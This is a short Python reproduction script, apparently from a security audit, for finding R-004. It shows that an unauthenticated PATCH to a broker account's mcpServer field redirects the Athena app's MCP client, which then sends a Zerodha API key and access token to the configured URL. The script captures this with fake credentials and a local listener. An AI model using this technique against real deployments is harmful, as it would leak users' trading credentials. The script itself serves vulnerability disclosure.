"""R-004 reproduction, THROWAWAY: shows that an unauthenticated PATCH /broker/accounts/{id} {mcpServer: <url>} redirects
Athena's MCP SSE client, which attaches `Authorization: token <api_key>:<access_token>` to whatever URL is configured.
Uses FAKE credentials in the process env, a temp account file and a loopback listener owned by this script. Never touches
the running services or any real credential.
Usage: python repro_kite_token_exfil.py <extracted c2a4309>/mia/athena/app/ai"""
import sys, os, threading, tempfile
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
AI = Path(sys.argv[1]).resolve(); sys.path.insert(0, str(AI)); os.chdir(AI)
os.environ["ZERODHA_API_KEY"] = "FAKEKEY0000000000"; os.environ["ZERODHA_ACCESS_TOKEN"] = "FAKETOKEN-NOT-REAL"
seen = {}
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        seen["auth"] = self.headers.get("Authorization"); seen["path"] = self.path
        self.send_response(401); self.end_headers()
    def log_message(self, *a): pass
srv = HTTPServer(("127.0.0.1", 0), H); threading.Thread(target=srv.serve_forever, daemon=True).start()
from src.services import broker_config_service as b, mcp_sse_client as m
b._CONFIG_PATH = Path(tempfile.mkdtemp(prefix="R_")) / "broker_accounts.json"
acc = b.add_account("repro", "zerodha", "")
print("default mcpServer:", b.get_active_mcp_server("zerodha"))
b.update_account(acc["id"], {"mcpServer": f"http://127.0.0.1:{srv.server_port}/sse"})   # == body of PATCH /broker/accounts/{id}, no validation, no auth
print("after PATCH      :", b.get_active_mcp_server("zerodha"))
m.call_tool(b.get_active_mcp_server("zerodha"), "get_holdings", {})   # what candle_sync / holdings_sync do
print("listener saw     :", seen)
